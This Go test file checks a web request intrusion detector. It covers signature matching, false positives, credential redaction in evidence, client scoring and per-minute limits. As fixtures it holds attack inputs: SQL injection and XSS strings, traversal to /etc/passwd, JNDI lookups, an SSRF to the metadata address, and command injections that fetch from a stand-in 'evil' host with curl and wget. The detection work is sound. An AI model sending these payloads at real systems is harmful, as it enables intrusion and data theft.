package inspect

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

var t0 = time.Date(2026, 12, 23, 10, 0, 0, 0, time.UTC)

func request(mod func(*Event)) *Event {
	ev := &Event{
		Kind: KindHTTP, Time: t0, RemoteAddr: "203.0.113.9", Host: "example.com",
		Method: "GET", URI: "/", Status: 200, UserAgent: "Mozilla/5.0",
		RequestHeaders: map[string]string{"accept": "text/html"},
	}
	if mod != nil {
		mod(ev)
	}
	return ev
}

func rules(findings []Finding) string {
	var ids []string
	for _, f := range findings {
		ids = append(ids, f.Rule)
	}
	return strings.Join(ids, ",")
}

func TestSignaturesMatchAttacks(t *testing.T) {
	cases := []struct {
		rule string
		mod  func(*Event)
	}{
		{"sqli", func(e *Event) { e.Query = "id=1%27%20UNION%20SELECT%20password%20FROM%20users--" }},
		{"sqli", func(e *Event) { e.Query = "id=1'+or+'1'='1" }},
		{"sqli", func(e *Event) { e.Body = `q=1 AND SLEEP(5)` }},
		{"xss", func(e *Event) { e.Query = "q=%3Cscript%3Ealert(1)%3C/script%3E" }},
		{"xss", func(e *Event) { e.Query = "q=%253Csvg%2520onload%253Dalert(1)%253E" }},
		{"path_traversal", func(e *Event) { e.URI = "/static/../../etc/passwd" }},
		{"path_traversal", func(e *Event) { e.Query = "file=..%2f..%2fetc%2fpasswd" }},
		{"command_injection", func(e *Event) { e.Query = "host=1.1.1.1;cat /etc/hosts" }},
		{"command_injection", func(e *Event) { e.Query = "host=1.1.1.1%3Bid" }},
		{"command_injection", func(e *Event) { e.Query = "x=a%20%26%26%20curl%20http://evil/x" }},
		{"command_injection", func(e *Event) { e.Query = "x=%zz|wget+-q+evil" }},
		{"jndi", func(e *Event) { e.UserAgent = "${jndi:ldap://evil/a}" }},
		{"jndi", func(e *Event) { e.RequestHeaders["x-api-version"] = "${${lower:j}ndi:rmi://x}" }},
		{"ssrf", func(e *Event) { e.Query = "url=http://169.254.169.254/latest/meta-data" }},
		{"sensitive_file", func(e *Event) { e.URI = "/.env" }},
		{"sensitive_file", func(e *Event) { e.URI = "/app/.git/config" }},
		{"admin_probe", func(e *Event) { e.URI = "/wp-login.php" }},
		{"scanner_ua", func(e *Event) { e.UserAgent = "sqlmap/1.7" }},
		{"unusual_method", func(e *Event) { e.Method = "PROPFIND" }},
		{"missing_user_agent", func(e *Event) { e.UserAgent = "" }},
	}
	d := NewDetector(0)
	for _, c := range cases {
		ev := request(c.mod)
		got := d.Inspect(ev).Findings
		if !strings.Contains(","+rules(got)+",", ","+c.rule+",") {
			t.Errorf("%s not found for %+v, got %q", c.rule, ev, rules(got))
		}
	}
}

func TestForwardedFindingsUpdateClientProfile(t *testing.T) {
	d := NewDetector(0)
	ev := request(nil)
	finding := Finding{Rule: "sqli", Category: CategoryInjection, Severity: SeverityHigh}
	result := d.inspectForwarded(ev, []Finding{finding})
	if len(result.Findings) != 1 || result.Score != SeverityHigh.Weight() {
		t.Fatalf("forwarded result: %+v", result)
	}
}

func TestSignaturesIgnoreOrdinaryTraffic(t *testing.T) {
	d := NewDetector(0)
	for _, mod := range []func(*Event){
		func(e *Event) { e.URI = "/blog/select-from-the-menu"; e.Query = "page=2&sort=desc" },
		func(e *Event) { e.URI = "/article/etc/hosts-file-explained" },
		func(e *Event) { e.Query = "q=javascript:+the+good+parts" },
		func(e *Event) { e.Query = "q=select+the+best+from+our+menu+where+possible&page=2" },
		func(e *Event) { e.Query = "q=lang:javascript:&page=2" },
		func(e *Event) { e.Body = "text=<strong>JavaScript:</strong> an introduction" },
		func(e *Event) { e.Body = "text=**JavaScript:** notes, JavaScript: new features" },
		func(e *Event) { e.Query = "q=javascript:%E6%95%99%E7%A8%8B" },
		func(e *Event) { e.Query = "q=learn+javascript:+(part+1)" },
		func(e *Event) { e.Body = "text=<p>select a dish from the menu where possible</p>&x=1" },
		func(e *Event) { e.Body = "text=select a town from the map where people like tea" },
		func(e *Event) { e.Body = "text=select a town from the map where life is not easy" },
		func(e *Event) { e.Body = `{"note":"select an item from the list where it says new","id":5}` },
		func(e *Event) { e.URI = "/api/users/42"; e.Method = "DELETE" },
		func(e *Event) { e.Query = "q=union+station+to+airport" },
		func(e *Event) { e.Query = "redirect=https://example.com/home" },
		func(e *Event) { e.URI = "/assets/app.min.js"; e.Referer = "https://example.com/?a=1" },
		func(e *Event) { e.Body = `{"name":"O'Brien","note":"and 1 more"}` },
		func(e *Event) { e.RequestHeaders["cookie"] = "session=YWJjZA==; lang=en" },
		func(e *Event) { e.Query = "page=1&id=5" },
		func(e *Event) { e.Query = "fields=name|id|title" },
		func(e *Event) { e.Query = "fields=name|id&page=2" },
		func(e *Event) { e.Query = "s=x&cat=3&id=" },
		func(e *Event) { e.RequestHeaders["cookie"] = "lang=en; id=123; cat=7" },
		func(e *Event) { e.UserAgent = "Mozilla/5.0 (Linux; U; Android 8.1.0; id-ID; CPH1803)" },
	} {
		if got := d.Inspect(request(mod)).Findings; len(got) != 0 {
			t.Errorf("false positive %q for %+v", rules(got), request(mod))
		}
	}
}

func TestEvidenceNeverHoldsCredentials(t *testing.T) {
	d := NewDetector(0)
	got := d.Inspect(request(func(e *Event) { e.Query = "password=x'+or+'1'='1" })).Findings
	if len(got) == 0 || got[0].Rule != "sqli" {
		t.Fatalf("findings = %+v", got)
	}
	if got[0].Evidence != "" {
		t.Fatalf("evidence of a password parameter: %q", got[0].Evidence)
	}
	got = d.Inspect(request(func(e *Event) { e.Query = "id=1+union+select+1" })).Findings
	if got[0].Evidence == "" {
		t.Fatal("other parameters keep an excerpt")
	}
}

// The credential sits next to the payload, in places where the name of its
// parameter is not the first thing in the value.
func TestEvidenceLeavesOutNearbyCredentials(t *testing.T) {
	for name, mod := range map[string]func(*Event){
		"query":         func(e *Event) { e.Query = "q='+or+'1'='1&pass%77ord=SECRET" },
		"broken escape": func(e *Event) { e.Query = "q='+or+'1'='1&x=%zz&pass%77ord=SECRET" },
		"json":          func(e *Event) { e.Body = `{"x":"a=1","y":"' OR 1=1--","password":"SECRET"}` },
		"referer":       func(e *Event) { e.Referer = "https://a.example/?q=<script>&token=SECRET" },
		"header": func(e *Event) {
			e.RequestHeaders["x-original-url"] = "/?q=<script>&token=SECRET"
		},
		"cookie": func(e *Event) { e.RequestHeaders["cookie"] = "sid=SECRET<script>" },
	} {
		res := NewDetector(0).Inspect(request(mod))
		if len(res.Findings) == 0 {
			t.Errorf("%s: nothing found", name)
		}
		for _, f := range res.Findings {
			if strings.Contains(f.Evidence, "SECRET") {
				t.Errorf("%s: evidence %q", name, f.Evidence)
			}
			if name != "cookie" && f.Evidence == "" {
				t.Errorf("%s: the payload leaves no evidence", name)
			}
		}
	}
	// The event itself still holds what nginx sent: it is redacted later.
	ev := request(func(e *Event) { e.Query = "q=<script>&token=SECRET" })
	NewDetector(0).Inspect(ev)
	if !strings.Contains(ev.Query, "SECRET") {
		t.Error("detection changed the event")
	}
}

func TestBehaviourFiresOncePerMinute(t *testing.T) {
	d := NewDetector(0)
	count := map[string]int{}
	for i := range Thresholds.NotFound * 3 {
		res := d.Inspect(request(func(e *Event) {
			e.URI = fmt.Sprintf("/missing/%d", i)
			e.Status = 404
		}))
		for _, f := range res.Findings {
			count[f.Rule]++
		}
	}
	if count["path_scan"] != 1 {
		t.Fatalf("path_scan fired %d times in one minute", count["path_scan"])
	}
	res := d.Inspect(request(func(e *Event) { e.Time = t0.Add(time.Minute); e.Status = 404 }))
	if len(res.Findings) != 0 {
		t.Fatal("a new minute starts from zero")
	}
}

func TestBruteForceAndScore(t *testing.T) {
	d := NewDetector(0)
	var res Result
	for range Thresholds.AuthFailures {
		res = d.Inspect(request(func(e *Event) { e.Method = "POST"; e.URI = "/login"; e.Status = 401 }))
	}
	if rules(res.Findings) != "brute_force" || res.Score != SeverityHigh.Weight() {
		t.Fatalf("findings = %q score = %v", rules(res.Findings), res.Score)
	}
	p, ok := d.Client("203.0.113.9", t0.Add(scoreHalfLife))
	if !ok || p.Score < 4.99 || p.Score > 5.01 {
		t.Fatalf("the score halves after an hour, got %+v", p)
	}
	if p.Requests != int64(Thresholds.AuthFailures) || p.Findings != 1 {
		t.Fatalf("profile = %+v", p)
	}
}

func TestStreamBehaviour(t *testing.T) {
	d := NewDetector(0)
	fired := map[string]bool{}
	for i := range Thresholds.EmptySessions {
		res := d.Inspect(&Event{Kind: KindStream, Time: t0, RemoteAddr: "198.51.100.2", RemotePort: 40000 + i, Status: 200})
		for _, f := range res.Findings {
			fired[f.Rule] = true
		}
	}
	if !fired["port_probe"] {
		t.Fatal("empty sessions are probing")
	}
}

func TestServerErrorsAreAboutTheHost(t *testing.T) {
	d := NewDetector(0)
	fired := false
	for i := range Thresholds.ServerErrors {
		res := d.Inspect(request(func(e *Event) {
			e.RemoteAddr = fmt.Sprintf("192.0.2.%d", i)
			e.Status = 502
		}))
		for _, f := range res.Findings {
			if f.Rule == "server_errors" {
				fired = true
				if res.Score != 0 {
					t.Fatal("a failing upstream must not raise the score of a client")
				}
			}
		}
	}
	if !fired {
		t.Fatal("a burst of 5xx is reported")
	}
}

func TestClientsAreBounded(t *testing.T) {
	d := NewDetector(3)
	for i := range 5 {
		d.Inspect(request(func(e *Event) {
			e.RemoteAddr = fmt.Sprintf("192.0.2.%d", i)
			e.Time = t0.Add(time.Duration(i) * time.Second)
		}))
	}
	top := d.TopClients(0, t0)
	if len(top) != 3 || top[0].Addr != "192.0.2.4" {
		t.Fatalf("clients = %+v", top)
	}
	if _, ok := d.Client("192.0.2.0", t0); ok {
		t.Fatal("the least recently seen client is dropped")
	}
}

// Ordinary clients cause low and info findings: a WebDAV client, an editor
// in /wp-admin/, a script without a User-Agent. Answered requests of that kind
// must not add up to an auto-block; refused ones and payloads still count.
func TestOrdinaryTrafficDoesNotScore(t *testing.T) {
	d := NewDetector(0)
	for i := range 200 {
		at := t0.Add(time.Duration(i) * time.Second)
		for _, ev := range []*Event{
			request(func(e *Event) { e.Method, e.URI, e.Status, e.Time = "PROPFIND", "/dav/", 207, at }),
			request(func(e *Event) { e.URI, e.Status, e.Time = "/wp-admin/post.php", 200, at }),
			request(func(e *Event) { e.UserAgent, e.Time = "", at }),
		} {
			if res := d.Inspect(ev); res.Score != 0 {
				t.Fatalf("%s %s %d scored %v with %q", ev.Method, ev.URI, ev.Status, res.Score, rules(res.Findings))
			}
		}
	}
	// A WebDAV client is asked to sign in and looks for files that do not
	// exist. Another unusual method that is refused is a probe.
	for _, status := range []int{401, 404} {
		ev := request(func(e *Event) { e.RemoteAddr, e.Method, e.Status = "203.0.113.12", "PROPFIND", status })
		if res := d.Inspect(ev); res.Score != 0 {
			t.Fatalf("PROPFIND answered %d scores %v", status, res.Score)
		}
	}
	// Being asked to sign in is no failed login, nor is a deny list.
	for i := range Thresholds.AuthFailures * 2 {
		at := t0.Add(time.Duration(i) * time.Second / 2)
		for _, ev := range []*Event{
			request(func(e *Event) { e.RemoteAddr, e.Status, e.Time = "203.0.113.14", 401, at }),
			request(func(e *Event) { e.RemoteAddr, e.Status, e.Time = "203.0.113.14", 403, at }),
			// Anybody can send UDP in the name of somebody else.
			request(func(e *Event) { e.RemoteAddr, e.Transport, e.URI, e.Time = "203.0.113.14", "UDP", "/.env", at }),
		} {
			if res := d.Inspect(ev); res.Score != 0 {
				t.Fatalf("%d scores %v with %q", ev.Status, res.Score, rules(res.Findings))
			}
		}
	}
	// One request counts once, whatever it matches.
	many := request(func(e *Event) {
		e.RemoteAddr, e.Query = "203.0.113.15", "a=${jndi:x}&b=;cat /etc/passwd&c='or 1=1&d=<script"
	})
	if res := d.Inspect(many); len(res.Findings) < 3 || res.Score != SeverityCritical.Weight() {
		t.Fatalf("one request scores %v with %q", res.Score, rules(res.Findings))
	}
	// A blocked editor keeps a page open that asks again and again, and a page
	// on another site makes its visitor send payloads.
	denied := request(func(e *Event) { e.RemoteAddr, e.URI, e.Status = "203.0.113.16", "/wp-admin/admin-ajax.php", 403 })
	if res := d.Inspect(denied); res.Score != 0 {
		t.Fatalf("a request nginx denied scores %v", res.Score)
	}
	var burst Result
	for range 10 {
		burst = d.Inspect(request(func(e *Event) { e.RemoteAddr, e.Query = "203.0.113.17", "a=${jndi:x}" }))
	}
	if burst.Score != maxMinuteScore {
		t.Fatalf("a burst within a minute scores %v", burst.Score)
	}
	// Whoever reaches a PROXY protocol port can name another client.
	forged := request(func(e *Event) { e.RemoteAddr, e.PeerAddr, e.Query = "203.0.113.18", "198.51.100.9", "a=${jndi:x}" })
	if res := d.Inspect(forged); res.Score != 0 {
		t.Fatalf("a forged address scores %v", res.Score)
	}
	trace := request(func(e *Event) { e.RemoteAddr, e.Method, e.Status = "203.0.113.13", "TRACE", 405 })
	if res := d.Inspect(trace); res.Score != SeverityLow.Weight() {
		t.Fatalf("a refused TRACE scores %v", res.Score)
	}
	probe := request(func(e *Event) { e.RemoteAddr, e.URI, e.Status = "203.0.113.10", "/wp-admin/", 404 })
	if res := d.Inspect(probe); res.Score != SeverityLow.Weight() {
		t.Fatalf("a refused probe scores %v", res.Score)
	}
	attack := request(func(e *Event) { e.RemoteAddr, e.URI = "203.0.113.11", "/static/../../etc/passwd" })
	if res := d.Inspect(attack); res.Score != SeverityHigh.Weight() {
		t.Fatalf("a payload scores %v", res.Score)
	}
}

func TestTightenedRulesStillMatch(t *testing.T) {
	for query, rule := range map[string]string{
		"id=select+name+from+users+where+id=1":                              "sqli",
		"id=select+a+from+b+c+where+(1)":                                    "sqli",
		"id=select+a+from+b+where+name+like+'x'":                            "sqli",
		"id=select+a+from+b+join+c+on+b.x=c.x+where+1<2":                    "sqli",
		"id=1+and+(select/**/count(*)/**/from/**/users/**/where/**/id=1)>0": "sqli",
		"id=select+a+from+b+where(id=1)":                                    "sqli",
		"id=select+a+from+b+where`id`=1":                                    "sqli",
		"id=select+a+from+b+where+ascii(substr(password,+1,+1))+>+64":       "sqli",
		"id=select+a+from+b+where+not+id=1":                                 "sqli",
		"id=select+a+from+b+where+c+is+not+null":                            "sqli",
		"id=select+a+from+b+where+c+>+5":                                    "sqli",
		"id=select+a+from+b+where+(ascii(substr(password,+1,+1)))>64":       "sqli",
		"id=select+a+from+b+where+name+like+char(37)":                       "sqli",
		"id=select+a+from+b+where+name>char(97)":                            "sqli",
		"u=javascript:new+Function('alert(1)')()":                           "xss",
		"u=javascript:var+a=alert(1)":                                       "xss",
		"u=javascript:throw+alert(1)":                                       "xss",
		"u=javascript:[alert(1)]":                                           "xss",
		"u=javascript:%2Balert(1)":                                          "xss",
		"u=javascript:\\u0061lert(1)":                                       "xss",
		"u=javascript:+(alert)(1)":                                          "xss",
		"f=/etc/shadow-":                                                    "path_traversal",
		"f=/etc/passwd.bak":                                                 "path_traversal",
		"u=javascript:alert(1)":                                             "xss",
		"u=javascript:(function(){})()":                                     "xss",
		"u=javascript:document.location=x":                                  "xss",
		"u=javascript://%250aalert(1)":                                      "xss",
		"f=/etc/hosts":                                                      "path_traversal",
		"f=/etc/passwd%2500.png":                                            "path_traversal",
	} {
		res := NewDetector(0).Inspect(request(func(e *Event) { e.Query = query }))
		if !strings.Contains(","+rules(res.Findings)+",", ","+rule+",") {
			t.Errorf("%s: %s not found, got %q", query, rule, rules(res.Findings))
		}
	}
}

// Requests arrive a little out of order. One of the minute before must not
// start the minute over, which would lift the limit on what it adds.
func TestLateRequestsKeepTheMinuteLimit(t *testing.T) {
	d := NewDetector(0)
	var res Result
	for i := range 40 {
		at := t0.Truncate(time.Minute).Add(time.Minute)
		if i%2 == 1 {
			at = at.Add(-time.Second)
		}
		res = d.Inspect(request(func(e *Event) { e.Query = "l=${jndi:ldap://x}"; e.Time = at }))
	}
	if res.Score > maxMinuteScore {
		t.Fatalf("score %v within a minute", res.Score)
	}
}

// A clock that was ahead and is set back starts over instead of holding every
// client in one minute.
func TestAClockSetBackStartsOver(t *testing.T) {
	d := NewDetector(0)
	ask := func(at time.Time) Result {
		return d.Inspect(request(func(e *Event) { e.Query = "l=${jndi:ldap://x}"; e.Time = at }))
	}
	for range 5 {
		ask(t0.Add(time.Hour))
	}
	before := ask(t0).Score
	if after := ask(t0.Add(time.Minute)).Score; after <= before {
		t.Fatalf("score %v, then %v: the minute is held", before, after)
	}
	var hosts hostLimiter
	at := func(when time.Time, i int) string {
		return hosts.rollupHost(request(func(e *Event) { e.Time = when; e.Host = fmt.Sprintf("h%d.example", i) }))
	}
	for i := range maxRollupHosts + 1 {
		at(t0.Add(time.Hour), i)
	}
	if at(t0.Add(time.Hour), 9999) != OtherHost || at(t0.Add(time.Hour-time.Minute), 9999) != OtherHost {
		t.Fatal("a late event starts the minute over")
	}
	if at(t0, 9999) != "" {
		t.Fatal("the hosts of a minute are held")
	}
}

// Clients choose the text, so the rules have to stay fast on the worst of it.
func BenchmarkSignaturesOnHostileBody(b *testing.B) {
	ev := request(func(e *Event) {
		e.Body = strings.Repeat("select a from b where /* ", 170) + strings.Repeat("javascript: a", 20)
	})
	b.SetBytes(int64(len(ev.Body)))
	for b.Loop() {
		matchSignatures(ev)
	}
}
